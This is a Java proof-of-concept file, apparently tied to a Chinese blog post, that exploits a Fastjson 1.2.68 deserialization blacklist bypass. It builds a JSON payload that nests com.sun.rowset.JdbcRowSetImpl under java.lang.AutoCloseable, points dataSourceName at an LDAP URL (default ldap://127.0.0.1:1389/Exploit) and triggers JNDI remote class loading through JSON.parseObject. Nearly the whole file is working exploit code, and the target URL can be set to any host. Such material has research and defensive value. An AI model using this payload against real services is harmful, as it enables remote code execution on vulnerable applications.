package com.nk7.v1268;

import com.alibaba.fastjson.JSON;

/**
 * 博客「1.2.68 绕过」链三：有限 JNDI
 * 虽然 JNDI 类被加入黑名单，但通过 AutoCloseable 仍可将其作为子类反序列化。
 * <p>
 * 前提：
 * 1. 业务代码中解析为 AutoCloseable.class
 * 2. 需在低版本 JDK（< 8u191）下运行（允许 LDAP 远程类加载）。
 */
public class Fastjson1268JndiPoc {

    public static void main(String[] args) {
        String ldapUrl = args.length > 0 ? args[0] : "ldap://127.0.0.1:1389/Exploit";
        
        String payload = "{\n"
                + "  \"@type\": \"java.lang.AutoCloseable\",\n"
                + "  \"@type\": \"com.sun.rowset.JdbcRowSetImpl\",\n"
                + "  \"dataSourceName\": \"" + ldapUrl + "\",\n"
                + "  \"autoCommit\": true\n"
                + "}";

        System.out.println("Payload (Limited JNDI via AutoCloseable): \n" + payload);
        try {
            // 漏洞触发点：业务代码中期望类型是 AutoCloseable
            JSON.parseObject(payload, AutoCloseable.class);
        } catch (Exception e) {
            System.out.println(e.getMessage());
        }
    }
}